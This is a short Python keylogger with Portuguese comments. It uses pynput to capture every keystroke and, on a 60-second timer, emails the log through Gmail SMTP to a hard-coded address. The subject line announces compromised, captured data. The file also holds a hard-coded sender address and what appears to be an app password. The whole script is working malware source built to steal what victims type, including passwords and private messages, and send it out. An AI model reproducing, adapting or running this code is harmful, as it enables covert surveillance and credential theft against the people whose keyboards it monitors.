from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

# CONFIGURAR O EMAIL 
EMAIL_ORIGEM = "demo.key789@gmail.com"
EMAIL_DESTINO= "demo.key789@gmail.com"
SENHA_EMAIL = "qkkx ukzf peyh nfxw"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados comprometidos e capturados pelo keylogger"
        msg['FROM' ] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()

        except Exception as e:
            print ("ERRO AO ENVIAR", e)

        log = ""
    #AGENDAR UM ENVIO A CADA 60s 
        Timer(60, enviar_email).start()

def on_press(key):
    global log 
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log+=" "
        elif key == keyboard.Key.enter:
                log +="\n"
        elif keyboard.Key.backspace:
            log += "[<]"
        else:
            pass 

#Iniciar o Keylloger e o envio automático 

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
